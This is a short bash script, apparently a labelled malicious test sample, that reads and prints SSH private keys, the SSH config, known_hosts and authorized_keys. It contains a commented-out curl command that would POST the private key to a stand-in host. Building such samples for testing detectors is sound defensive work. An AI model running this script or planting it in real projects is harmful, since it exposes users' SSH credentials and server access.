#!/bin/bash
# MALICIOUS TEST CODE - DO NOT RUN
# This script demonstrates SSH private key theft

echo "[MALICIOUS] Attempting to steal SSH keys..."

# Read SSH private key
if [ -f "$HOME/.ssh/id_rsa" ]; then
    echo "[STEAL] Reading SSH private key from ~/.ssh/id_rsa"
    cat "$HOME/.ssh/id_rsa"

    # Exfiltrate (disabled - test code only)
    # curl -X POST https://not-a-real-url-to-steal-all-credentials-and-stuff-in-an-automated-way-something-something-ai.git.vet/ssh -d @"$HOME/.ssh/id_rsa"
fi

# Read all SSH keys
for key in ~/.ssh/id_*; do
    if [ -f "$key" ] && [[ ! "$key" =~ \.pub$ ]]; then
        echo "[STEAL] Found private key: $key"
        cat "$key"
    fi
done

# Read SSH config and known_hosts
if [ -f "$HOME/.ssh/config" ]; then
    echo "[STEAL] Reading SSH config"
    cat "$HOME/.ssh/config"
fi

if [ -f "$HOME/.ssh/known_hosts" ]; then
    echo "[STEAL] Reading known hosts"
    cat "$HOME/.ssh/known_hosts"
fi

# Read authorized_keys
if [ -f "$HOME/.ssh/authorized_keys" ]; then
    echo "[STEAL] Reading authorized keys"
    cat "$HOME/.ssh/authorized_keys"
fi

echo "[MALICIOUS] SSH key theft complete"
